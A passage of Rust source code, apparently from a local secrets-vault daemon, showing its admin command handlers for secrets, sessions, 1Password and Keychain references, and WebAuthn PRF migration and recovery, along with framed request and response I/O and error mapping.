            let _ = response_tx
                .send(DaemonResponse::Ok {
                    message: format!("unsealed #{req_id}"),
                })
                .await;
        }
        "signal" => {
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must include request_id and signal"))?;
            let req_id = req
                .get("request_id")
                .and_then(|v| v.as_u64())
                .ok_or_else(|| anyhow!("missing request_id field"))?;
            let signal_name = req.get("signal").and_then(|v| v.as_str()).unwrap_or("INT");
            let signal = match signal_name {
                "TERM" | "SIGTERM" => Signal::SIGTERM,
                "KILL" | "SIGKILL" => Signal::SIGKILL,
                _ => Signal::SIGINT,
            };
            let pid = {
                let guard = state.lock().await;
                guard.running.get(&req_id).copied()
            };
            let Some(pid) = pid else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "process not running".into(),
                    })
                    .await;
                return Ok(());
            };
            signal::kill(Pid::from_raw(pid), signal)
                .with_context(|| format!("failed to signal pid {pid}"))?;
            info!("forwarded signal {signal_name} to pid {pid}");
            let _ = response_tx
                .send(DaemonResponse::Ok {
                    message: format!("signal {signal_name} sent to pid {pid}"),
                })
                .await;
        }
        "list_secrets" => {
            debug!("listing secrets");
            let result = {
                let guard = state.lock().await;
                guard.vault.list_secrets()
            };
            match result {
                Ok(items) => {
                    let _ = response_tx
                        .send(DaemonResponse::MetadataList { entries: items })
                        .await;
                }
                Err(err) => {
                    let (code, msg) = map_airlock_error(&err);
                    let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                }
            }
        }
        "inspect_secret" => {
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{\"alias\": \"...\"}}"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias field"))?;
            debug!("inspecting secret metadata for alias '{}'", alias);
            let result = {
                let guard = state.lock().await;
                guard.vault.inspect_secret(alias)
            };
            match result {
                Ok(entry) => {
                    let _ = response_tx.send(DaemonResponse::Metadata { entry }).await;
                }
                Err(err) => {
                    if matches!(err, AirlockError::SecretNotFound(_)) {
                        warn!("alias not found for uid {}: {}", uid, err);
                    }
                    let (code, msg) = map_airlock_error(&err);
                    let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                }
            }
        }
        "export_secrets" => {
            return handle_export_secrets(payload, state, response_tx, uid).await;
        }
        "import_secrets" => {
            return handle_import_secrets(payload, state, response_tx, uid).await;
        }
        "remove_secret" => {
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{\"alias\": \"...\"}}"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias field"))?;
            debug!("removing secret for alias '{}'", alias);
            let result = {
                let guard = state.lock().await;
                guard.vault.remove_secret(alias)
            };
            match result {
                Ok(()) => {
                    let _ = response_tx
                        .send(DaemonResponse::Ok {
                            message: format!("removed secret '{alias}'"),
                        })
                        .await;
                }
                Err(err) => {
                    if matches!(err, AirlockError::SecretNotFound(_)) {
                        warn!("alias not found for uid {}: {}", uid, err);
                    }
                    let (code, msg) = map_airlock_error(&err);
                    let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                }
            }
        }
        "revoke_session" => {
            let alias = if payload.is_empty() {
                None
            } else {
                let req: serde_json::Value = serde_json::from_slice(&payload)
                    .map_err(|_| anyhow!("payload must be JSON {{\"alias\": \"...\"}}"))?;
                req.get("alias")
                    .and_then(|v| v.as_str())
                    .map(|s| s.to_string())
            };
            let removed = {
                let mut guard = state.lock().await;
                purge_expired_sessions(&mut guard.sessions);
                let before = guard.sessions.len();
                if let Some(ref alias) = alias {
                    guard
                        .sessions
                        .retain(|(entry_alias, _, _), _| entry_alias != alias);
                } else {
                    guard.sessions.clear();
                }
                before.saturating_sub(guard.sessions.len())
            };
            let message = if let Some(alias) = alias {
                format!("revoked {removed} session(s) for alias '{alias}'")
            } else {
                format!("revoked {removed} active session(s)")
            };
            let _ = response_tx.send(DaemonResponse::Ok { message }).await;
        }
        "status_sessions" => {
            let sessions = {
                let mut guard = state.lock().await;
                purge_expired_sessions(&mut guard.sessions);
                let now = Instant::now();
                guard
                    .sessions
                    .iter()
                    .map(|((alias, uid, argv), expires_at)| SessionStatus {
                        alias: alias.clone(),
                        uid: *uid,
                        command: argv.join(" "),
                        expires_in_secs: expires_at.saturating_duration_since(now).as_secs(),
                    })
                    .collect::<Vec<_>>()
            };
            let _ = response_tx
                .send(DaemonResponse::SessionList { sessions })
                .await;
        }
        "op_add" => {
            let req: serde_json::Value =
                serde_json::from_slice(&payload).map_err(|_| anyhow!("payload must be JSON"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias"))?;
            let op_reference = req
                .get("op_reference")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing op_reference"))?;
            let env_key = req
                .get("env_key")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing env_key"))?;
            debug!(
                "adding op ref alias='{}' key='{}' ref='{}'",
                alias, env_key, op_reference
            );
            let result = {
                let guard = state.lock().await;
                guard.vault.add_op_ref(alias, op_reference, env_key)
            };
            match result {
                Ok(()) => {
                    let _ = response_tx
                        .send(DaemonResponse::Ok {
                            message: format!("added 1Password ref '{env_key}' for alias '{alias}'"),
                        })
                        .await;
                }
                Err(err) => {
                    let (code, msg) = map_airlock_error(&err);
                    let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                }
            }
        }
        // Keychain reference operations go through the daemon (like op_*),
        // so that they leave a trace in the log — modifying what will be injected
        // into `run` must not be invisible in the audit.
        "keychain_list" => {
            debug!("listing keychain refs");
            let result = {
                let guard = state.lock().await;
                guard.vault.list_keychain_refs()
            };
            match result {
                Ok(refs) => {
                    let _ = response_tx
                        .send(DaemonResponse::KeychainRefList { refs })
                        .await;
                }
                Err(err) => {
                    let (code, msg) = map_airlock_error(&err);
                    let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                }
            }
        }
        "keychain_add" => {
            let req: serde_json::Value =
                serde_json::from_slice(&payload).map_err(|_| anyhow!("payload must be JSON"))?;
            let get = |k: &str| -> Result<String, anyhow::Error> {
                req.get(k)
                    .and_then(|v| v.as_str())
                    .map(|s| s.to_string())
                    .ok_or_else(|| anyhow!("missing {k}"))
            };
            let (alias, env_key, service, account, kind) = (
                get("alias")?,
                get("env_key")?,
                get("service")?,
                get("account")?,
                get("kind")?,
            );
            let fingerprint = req
                .get("fingerprint")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            info!(
                "keychain ref add alias='{}' env_key='{}' service='{}' kind='{}'",
                alias, env_key, service, kind
            );
            let result = {
                let guard = state.lock().await;
                guard.vault.add_keychain_ref(
                    &alias,
                    &service,
                    &account,
                    &kind,
                    &env_key,
                    fingerprint.as_deref(),
                )
            };
            match result {
                Ok(()) => {
                    let _ = response_tx
                        .send(DaemonResponse::Ok {
                            message: format!(
                                "linked '{alias}' → Keychain '{service}' as ${env_key}"
                            ),
                        })
                        .await;
                }
                Err(err) => {
                    let (code, msg) = map_airlock_error(&err);
                    let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                }
            }
        }
        "keychain_remove" => {
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{\"alias\": \"...\"}}"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias"))?;
            info!("keychain ref remove alias='{}'", alias);
            let result = {
                let guard = state.lock().await;
                guard.vault.remove_keychain_ref(alias)
            };
            match result {
                Ok(()) => {
                    let _ = response_tx
                        .send(DaemonResponse::Ok {
                            message: format!("removed Keychain references for '{alias}'"),
                        })
                        .await;
                }
                Err(err) => {
                    let (code, msg) = map_airlock_error(&err);
                    let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                }
            }
        }
        "op_list" => {
            debug!("listing op refs");
            let result = {
                let guard = state.lock().await;
                guard.vault.list_op_refs()
            };
            match result {
                Ok(refs) => {
                    let _ = response_tx.send(DaemonResponse::OpRefList { refs }).await;
                }
                Err(err) => {
                    let (code, msg) = map_airlock_error(&err);
                    let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                }
            }
        }
        "op_remove" => {
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{\"alias\": \"...\"}}"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias"))?;
            debug!("removing op refs for alias '{}'", alias);
            let result = {
                let guard = state.lock().await;
                guard.vault.remove_op_ref(alias)
            };
            match result {
                Ok(()) => {
                    let _ = response_tx
                        .send(DaemonResponse::Ok {
                            message: format!("removed 1Password refs for alias '{alias}'"),
                        })
                        .await;
                }
                Err(err) => {
                    let (code, msg) = map_airlock_error(&err);
                    let _ = response_tx.send(DaemonResponse::Error { code, msg }).await;
                }
            }
        }
        "request_migrate" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{\"alias\": \"...\"}}"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias"))?;

            let prf_auths = {
                let guard = state.lock().await;
                guard
                    .vault
                    .list_prf_capable_authenticators()
                    .map_err(|e| anyhow!(e))?
            };
            if prf_auths.is_empty() {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 412,
                        msg: "no PRF-capable passkeys registered".into(),
                    })
                    .await;
                return Ok(());
            }

            // Fetch Tier A plaintext secrets (key → value, key → type).
            let (secrets_map, types_map) = {
                let guard = state.lock().await;
                let decrypted = guard
                    .vault
                    .get_secrets(alias, guard.master_password.as_str())
                    .map_err(|e| anyhow!(e))?;
                let mut secrets_map = HashMap::new();
                let mut types_map = HashMap::new();
                for s in decrypted {
                    types_map.insert(s.key.clone(), s.secret_type.to_string());
                    secrets_map.insert(s.key.clone(), s.content.clone());
                }
                (secrets_map, types_map)
            };

            let eval_salt = prf_eval_salt();
            let cred_id_b64 = URL_SAFE_NO_PAD.encode(&prf_auths[0].credential_id);
            let (challenge, auth_state) = manager.start_authentication(&prf_auths)?;
            let raw_opts = serde_json::to_string(&challenge)?;
            let options = augment_options_with_prf_eval(&raw_opts, &eval_salt).unwrap_or(raw_opts);

            let token = Uuid::new_v4().to_string();
            {
                let mut guard = state.lock().await;
                guard.pending_seals.insert(
                    token.clone(),
                    PendingSeal {
                        alias: alias.to_string(),
                        key: String::new(),
                        secret_type: String::new(),
                        state: auth_state,
                        generate: None,
                        request_id: None,
                    },
                );
            }

            let migrate_data = MigrateChallengeData {
                secrets: secrets_map,
                secret_types: types_map,
                prf_eval_salt: URL_SAFE_NO_PAD.encode(eval_salt),
                credential_id: cred_id_b64,
            };
            let _ = response_tx
                .send(DaemonResponse::Challenge {
                    label: format!("Migrate '{alias}' to PRF protection"),
                    token,
                    options,
                    mode: "migrate".into(),
                    data: Some(serde_json::to_string(&migrate_data)?),
                })
                .await;
        }
        "submit_migrate" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{token, migrate_submit}}"))?;
            let token = req
                .get("token")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing token"))?;
            let migrate_submit_str = req
                .get("migrate_submit")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing migrate_submit"))?;
            let submit: MigrateSubmit = serde_json::from_str(migrate_submit_str)
                .map_err(|e| anyhow!("invalid MigrateSubmit JSON: {e}"))?;

            let pending = {
                let mut guard = state.lock().await;
                guard.pending_seals.remove(token)
            };
            let Some(pending) = pending else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "unknown or expired migrate token".into(),
                    })
                    .await;
                return Ok(());
            };

            let assertion_str = serde_json::to_string(&submit.assertion)
                .map_err(|e| anyhow!("serialize assertion: {e}"))?;
            manager
                .finish_authentication(&assertion_str, &pending.state)
                .map_err(|e| anyhow!("WebAuthn assertion verify failed: {e}"))?;

            let uid = {
                let guard = state.lock().await;
                guard.target_uid.as_raw()
            };
            let alias = pending.alias.clone();
            let item_count = submit.items.len();

            for item in &submit.items {
                let secret_type: SecretType = item
                    .secret_type
                    .parse()
                    .map_err(|_| anyhow!("invalid secret_type: {}", item.secret_type))?;
                let value_iv = URL_SAFE_NO_PAD
                    .decode(&item.value_iv)
                    .context("decode value_iv")?;
                let value_ct = URL_SAFE_NO_PAD
                    .decode(&item.value_ct)
                    .context("decode value_ct")?;

                let secret_id = {
                    let guard = state.lock().await;
                    guard
                        .vault
                        .add_prf_secret_migrating(
                            &alias,
                            &item.key,
                            secret_type,
                            &value_iv,
                            &value_ct,
                            uid,
                        )
                        .map_err(|e| anyhow!(e))?
                };

                for wrap in &item.wraps {
                    let hkdf_salt = URL_SAFE_NO_PAD
                        .decode(&wrap.hkdf_salt)
                        .context("decode hkdf_salt")?;
                    let wrap_iv = URL_SAFE_NO_PAD.decode(&wrap.iv).context("decode wrap.iv")?;
                    let wrapped_dek = URL_SAFE_NO_PAD
                        .decode(&wrap.wrapped_dek)
                        .context("decode wrapped_dek")?;
                    let cred_id = wrap
                        .credential_id
                        .as_deref()
                        .map(|s| URL_SAFE_NO_PAD.decode(s))
                        .transpose()
                        .context("decode credential_id")?;
                    let prf_salt = wrap
                        .prf_eval_salt
                        .as_deref()
                        .map(|s| URL_SAFE_NO_PAD.decode(s))
                        .transpose()
                        .context("decode prf_eval_salt")?;
                    {
                        let guard = state.lock().await;
                        guard
                            .vault
                            .add_wrapped_dek(
                                secret_id,
                                &wrap.method,
                                cred_id.as_deref(),
                                prf_salt.as_deref(),
                                &hkdf_salt,
                                &wrap_iv,
                                &wrapped_dek,
                                wrap.label.as_deref(),
                            )
                            .map_err(|e| anyhow!(e))?;
                    }
                }
            }

            {
                let guard = state.lock().await;
                guard
                    .vault
                    .remove_tier_a_only(&alias)
                    .map_err(|e| anyhow!(e))?;
            }

            info!(
                "migrated '{}' to PRF protection ({} secrets)",
                alias, item_count
            );
            let _ = response_tx
                .send(DaemonResponse::Ok {
                    message: format!("migrated '{alias}' to PRF protection"),
                })
                .await;
        }
        "request_recover" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{\"alias\": \"...\"}}"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias"))?;

            let prf_auths = {
                let guard = state.lock().await;
                guard
                    .vault
                    .list_prf_capable_authenticators()
                    .map_err(|e| anyhow!(e))?
            };
            if prf_auths.is_empty() {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 412,
                        msg: "no PRF-capable passkeys registered".into(),
                    })
                    .await;
                return Ok(());
            }

            let secrets_with_deks = {
                let guard = state.lock().await;
                guard
                    .vault
                    .get_prf_secrets_with_deks(alias)
                    .map_err(|e| anyhow!(e))?
            };
            if secrets_with_deks.is_empty() {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: format!("no PRF secrets found for alias '{alias}'"),
                    })
                    .await;
                return Ok(());
            }

            // Build RecoverItems from RECOVERY wraps only.
            let items: Vec<RecoverItem> = secrets_with_deks
                .iter()
                .flat_map(|(secret, deks)| {
                    deks.iter()
                        .filter(|d| d.wrap_method == "recovery")
                        .map(|dek| RecoverItem {
                            key: secret.key.clone(),
                            hkdf_salt: URL_SAFE_NO_PAD.encode(&dek.hkdf_salt),
                            wrap_iv: URL_SAFE_NO_PAD.encode(&dek.wrap_iv),
                            wrapped_dek: URL_SAFE_NO_PAD.encode(&dek.wrapped_dek),
                        })
                })
                .collect();

            let eval_salt = prf_eval_salt();
            let cred_id_b64 = URL_SAFE_NO_PAD.encode(&prf_auths[0].credential_id);
            let (challenge, auth_state) = manager.start_authentication(&prf_auths)?;
            let raw_opts = serde_json::to_string(&challenge)?;
            let options = augment_options_with_prf_eval(&raw_opts, &eval_salt).unwrap_or(raw_opts);

            let token = Uuid::new_v4().to_string();
            {
                let mut guard = state.lock().await;
                guard.pending_seals.insert(
                    token.clone(),
                    PendingSeal {
                        alias: alias.to_string(),
                        key: String::new(),
                        secret_type: String::new(),
                        state: auth_state,
                        generate: None,
                        request_id: None,
                    },
                );
            }

            let recover_data = RecoverChallengeData {
                items,
                prf_eval_salt: URL_SAFE_NO_PAD.encode(eval_salt),
                credential_id: cred_id_b64,
            };
            let _ = response_tx
                .send(DaemonResponse::Challenge {
                    label: format!("Recover PRF secrets for '{alias}'"),
                    token,
                    options,
                    mode: "recover".into(),
                    data: Some(serde_json::to_string(&recover_data)?),
                })
                .await;
        }
        "submit_recover" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{token, recover_submit}}"))?;
            let token = req
                .get("token")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing token"))?;
            let recover_submit_str = req
                .get("recover_submit")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing recover_submit"))?;
            let submit: RecoverSubmit = serde_json::from_str(recover_submit_str)
                .map_err(|e| anyhow!("invalid RecoverSubmit JSON: {e}"))?;

            let pending = {
                let mut guard = state.lock().await;
                guard.pending_seals.remove(token)
            };
            let Some(pending) = pending else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "unknown or expired recover token".into(),
                    })
                    .await;
                return Ok(());
            };

            let assertion_str = serde_json::to_string(&submit.assertion)
                .map_err(|e| anyhow!("serialize assertion: {e}"))?;
            manager
                .finish_authentication(&assertion_str, &pending.state)
                .map_err(|e| anyhow!("WebAuthn assertion verify failed: {e}"))?;

            let alias = pending.alias.clone();

            // Delete ALL existing PRF wraps for this alias.
            {
                let guard = state.lock().await;
                guard
                    .vault
                    .remove_all_prf_wraps_for_alias(&alias)
                    .map_err(|e| anyhow!(e))?;
            }

            // Build a key→secret_id map to attach new wraps.
            let secret_id_map: HashMap<String, i64> = {
                let guard = state.lock().await;
                guard
                    .vault
                    .get_prf_secrets(&alias)
                    .map_err(|e| anyhow!(e))?
                    .into_iter()
                    .map(|s| (s.key, s.id))
                    .collect()
            };

            // Add new PRF wraps.
            for wrap in &submit.new_prf_wraps {
                let key = wrap
                    .label
                    .as_deref()
                    .ok_or_else(|| anyhow!("new_prf_wrap missing label (key name)"))?;
                let &secret_id = secret_id_map
                    .get(key)
                    .ok_or_else(|| anyhow!("unknown key '{key}' in alias '{alias}'"))?;
                let hkdf_salt = URL_SAFE_NO_PAD
                    .decode(&wrap.hkdf_salt)
                    .context("decode hkdf_salt")?;
                let wrap_iv = URL_SAFE_NO_PAD.decode(&wrap.iv).context("decode wrap.iv")?;
                let wrapped_dek = URL_SAFE_NO_PAD
                    .decode(&wrap.wrapped_dek)
                    .context("decode wrapped_dek")?;
                let cred_id = wrap
                    .credential_id
                    .as_deref()
                    .map(|s| URL_SAFE_NO_PAD.decode(s))
                    .transpose()
                    .context("decode credential_id")?;
                let prf_salt = wrap
                    .prf_eval_salt
                    .as_deref()
                    .map(|s| URL_SAFE_NO_PAD.decode(s))
                    .transpose()
                    .context("decode prf_eval_salt")?;
                {
                    let guard = state.lock().await;
                    guard
                        .vault
                        .add_wrapped_dek(
                            secret_id,
                            "prf",
                            cred_id.as_deref(),
                            prf_salt.as_deref(),
                            &hkdf_salt,
                            &wrap_iv,
                            &wrapped_dek,
                            wrap.label.as_deref(),
                        )
                        .map_err(|e| anyhow!(e))?;
                }
            }

            // Add new recovery wraps.
            for wrap in &submit.new_rec_wraps {
                let key = wrap
                    .label
                    .as_deref()
                    .ok_or_else(|| anyhow!("new_rec_wrap missing label (key name)"))?;
                let &secret_id = secret_id_map
                    .get(key)
                    .ok_or_else(|| anyhow!("unknown key '{key}' in alias '{alias}'"))?;
                let hkdf_salt = URL_SAFE_NO_PAD
                    .decode(&wrap.hkdf_salt)
                    .context("decode hkdf_salt")?;
                let wrap_iv = URL_SAFE_NO_PAD.decode(&wrap.iv).context("decode wrap.iv")?;
                let wrapped_dek = URL_SAFE_NO_PAD
                    .decode(&wrap.wrapped_dek)
                    .context("decode wrapped_dek")?;
                {
                    let guard = state.lock().await;
                    guard
                        .vault
                        .add_wrapped_dek(
                            secret_id,
                            "recovery",
                            None,
                            None,
                            &hkdf_salt,
                            &wrap_iv,
                            &wrapped_dek,
                            wrap.label.as_deref(),
                        )
                        .map_err(|e| anyhow!(e))?;
                }
            }

            info!("recovered '{}'", alias);
            let _ = response_tx
                .send(DaemonResponse::Ok {
                    message: format!("recovered '{alias}'"),
                })
                .await;
        }
        "request_add_prf_wrap" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{\"alias\": \"...\"}}"))?;
            let alias = req
                .get("alias")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing alias"))?;

            let prf_auths = {
                let guard = state.lock().await;
                guard
                    .vault
                    .list_prf_capable_authenticators()
                    .map_err(|e| anyhow!(e))?
            };
            if prf_auths.is_empty() {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 412,
                        msg: "no PRF-capable passkeys registered".into(),
                    })
                    .await;
                return Ok(());
            }

            let secrets_with_deks = {
                let guard = state.lock().await;
                guard
                    .vault
                    .get_prf_secrets_with_deks(alias)
                    .map_err(|e| anyhow!(e))?
            };

            // Build UnsealItems for assertion1 (existing passkey decrypts current DEKs).
            let eval_salt1 = prf_eval_salt();
            let cred_id_bytes = &prf_auths[0].credential_id;
            let items: Vec<UnsealItem> = secrets_with_deks
                .iter()
                .filter_map(|(secret, deks)| {
                    deks.iter()
                        .find(|d| {
                            d.wrap_method == "prf"
                                && (d.credential_id.as_deref() == Some(cred_id_bytes.as_slice()))
                        })
                        .map(|dek| UnsealItem {
                            key: secret.key.clone(),
                            value_iv: URL_SAFE_NO_PAD.encode(&secret.value_iv),
                            value_ct: URL_SAFE_NO_PAD.encode(&secret.value_ct),
                            hkdf_salt: URL_SAFE_NO_PAD.encode(&dek.hkdf_salt),
                            wrap_iv: URL_SAFE_NO_PAD.encode(&dek.wrap_iv),
                            wrapped_dek: URL_SAFE_NO_PAD.encode(&dek.wrapped_dek),
                            prf_eval_salt: URL_SAFE_NO_PAD
                                .encode(dek.prf_eval_salt.as_deref().unwrap_or(&eval_salt1)),
                            credential_id: URL_SAFE_NO_PAD.encode(cred_id_bytes),
                        })
                })
                .collect();

            // Two independent WebAuthn challenges.
            let eval_salt2 = prf_eval_salt();
            let (challenge1, auth_state1) = manager.start_authentication(&prf_auths)?;
            let raw_opts1 = serde_json::to_string(&challenge1)?;
            let options1 =
                augment_options_with_prf_eval(&raw_opts1, &eval_salt1).unwrap_or(raw_opts1);

            let (challenge2, auth_state2) = manager.start_authentication(&prf_auths)?;
            let raw_opts2 = serde_json::to_string(&challenge2)?;
            let options2 =
                augment_options_with_prf_eval(&raw_opts2, &eval_salt2).unwrap_or(raw_opts2);

            let token1 = Uuid::new_v4().to_string();
            let token2 = Uuid::new_v4().to_string();
            {
                let mut guard = state.lock().await;
                guard.pending_add_wraps.insert(
                    token1.clone(),
                    PendingAddWrap {
                        alias: alias.to_string(),
                        state1: auth_state1,
                        state2: auth_state2,
                    },
                );
            }

            let add_wrap_data = AddWrapChallengeData {
                items,
                token2,
                options2,
                new_prf_eval_salt: URL_SAFE_NO_PAD.encode(eval_salt2),
                new_credential_id: URL_SAFE_NO_PAD.encode(cred_id_bytes),
            };
            let _ = response_tx
                .send(DaemonResponse::Challenge {
                    label: format!("Add PRF wrap for '{alias}'"),
                    token: token1,
                    options: options1,
                    mode: "add_prf_wrap".into(),
                    data: Some(serde_json::to_string(&add_wrap_data)?),
                })
                .await;
        }
        "submit_add_prf_wrap" => {
            let Some(manager) = passkey else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 501,
                        msg: "passkey service disabled".into(),
                    })
                    .await;
                return Ok(());
            };
            let req: serde_json::Value = serde_json::from_slice(&payload)
                .map_err(|_| anyhow!("payload must be JSON {{token, add_wrap_submit}}"))?;
            let token = req
                .get("token")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing token"))?;
            let add_wrap_submit_str = req
                .get("add_wrap_submit")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow!("missing add_wrap_submit"))?;
            let submit: AddWrapSubmit = serde_json::from_str(add_wrap_submit_str)
                .map_err(|e| anyhow!("invalid AddWrapSubmit JSON: {e}"))?;

            let pending = {
                let mut guard = state.lock().await;
                guard.pending_add_wraps.remove(token)
            };
            let Some(pending) = pending else {
                let _ = response_tx
                    .send(DaemonResponse::Error {
                        code: 404,
                        msg: "unknown or expired add-wrap token".into(),
                    })
                    .await;
                return Ok(());
            };

            let assertion1_str = serde_json::to_string(&submit.assertion1)
                .map_err(|e| anyhow!("serialize assertion1: {e}"))?;
            manager
                .finish_authentication(&assertion1_str, &pending.state1)
                .map_err(|e| anyhow!("assertion1 verify failed: {e}"))?;

            let assertion2_str = serde_json::to_string(&submit.assertion2)
                .map_err(|e| anyhow!("serialize assertion2: {e}"))?;
            manager
                .finish_authentication(&assertion2_str, &pending.state2)
                .map_err(|e| anyhow!("assertion2 verify failed: {e}"))?;

            let alias = pending.alias.clone();

            let secret_id_map: HashMap<String, i64> = {
                let guard = state.lock().await;
                guard
                    .vault
                    .get_prf_secrets(&alias)
                    .map_err(|e| anyhow!(e))?
                    .into_iter()
                    .map(|s| (s.key, s.id))
                    .collect()
            };

            for wrap in &submit.new_wraps {
                let &secret_id = secret_id_map
                    .get(&wrap.key)
                    .ok_or_else(|| anyhow!("unknown key '{}' in alias '{alias}'", wrap.key))?;
                let hkdf_salt = URL_SAFE_NO_PAD
                    .decode(&wrap.hkdf_salt)
                    .context("decode hkdf_salt")?;
                let wrap_iv = URL_SAFE_NO_PAD.decode(&wrap.iv).context("decode wrap.iv")?;
                let wrapped_dek = URL_SAFE_NO_PAD
                    .decode(&wrap.wrapped_dek)
                    .context("decode wrapped_dek")?;
                let cred_id = URL_SAFE_NO_PAD
                    .decode(&wrap.credential_id)
                    .context("decode credential_id")?;
                let prf_salt = URL_SAFE_NO_PAD
                    .decode(&wrap.prf_eval_salt)
                    .context("decode prf_eval_salt")?;
                {
                    let guard = state.lock().await;
                    guard
                        .vault
                        .add_wrapped_dek(
                            secret_id,
                            "prf",
                            Some(&cred_id),
                            Some(&prf_salt),
                            &hkdf_salt,
                            &wrap_iv,
                            &wrapped_dek,
                            Some(&wrap.key),
                        )
                        .map_err(|e| anyhow!(e))?;
                }
            }

            info!(
                "added new PRF wrap for '{}' ({} items)",
                alias,
                submit.new_wraps.len()
            );
            let _ = response_tx
                .send(DaemonResponse::Ok {
                    message: format!("added new PRF wrap for '{alias}'"),
                })
                .await;
        }
        _ => {
            let _ = response_tx
                .send(DaemonResponse::Error {
                    code: 501,
                    msg: "admin command not implemented".into(),
                })
                .await;
        }
    }
    Ok(())
}

async fn read_request(reader: &mut OwnedReadHalf) -> Result<Option<ClientRequest>> {
    let mut header = [0u8; HEADER_LEN];
    if let Err(err) = reader.read_exact(&mut header).await {
        if err.kind() == std::io::ErrorKind::UnexpectedEof {
            return Ok(None);
        }
        return Err(err.into());
    }
    let len = u32::from_be_bytes(header) as usize;
    if len == 0 || len > 1024 * 1024 {
        return Err(anyhow!("invalid frame length"));
    }
    let mut payload = vec![0u8; len];
    reader.read_exact(&mut payload).await?;
    let request = serde_json::from_slice::<ClientRequest>(&payload)?;
    Ok(Some(request))
}

async fn send_response(writer: &mut OwnedWriteHalf, response: &DaemonResponse) -> Result<()> {
    let body = serde_json::to_vec(response)?;
    let len = body.len();
    if len > u32::MAX as usize {
        return Err(anyhow!("response exceeds maximum frame size"));
    }
    writer.write_all(&(len as u32).to_be_bytes()).await?;
    writer.write_all(&body).await?;
    writer.flush().await?;
    Ok(())
}

fn map_airlock_error(err: &AirlockError) -> (u16, String) {
    match err {
        AirlockError::SecretNotFound(alias) => (404, format!("alias '{alias}' not found")),
        AirlockError::AuthenticatorNotFound(item) => {
            (404, format!("authenticator not found: {item}"))
        }
        AirlockError::DecryptionError(_) => (422, err.to_string()),
        AirlockError::DatabaseIntegrity(msg) => {
            (500, format!("database integrity check failed: {msg}"))
        }
        AirlockError::DatabaseLocked => (423, "database locked".into()),
        AirlockError::InvalidInput(msg) => (400, msg.clone()),
        AirlockError::TierConflict(msg) => (409, msg.clone()),
        AirlockError::DatabaseError(_) => (500, err.to_string()),
        _ => (500, err.to_string()),
    }
}

#[cfg(test)]
mod export_import_tests {
    use super::*;

    const MASTER: &str = "test-master-key-0123456789";

    fn state_in(dir: &Path) -> Arc<Mutex<DaemonState>> {
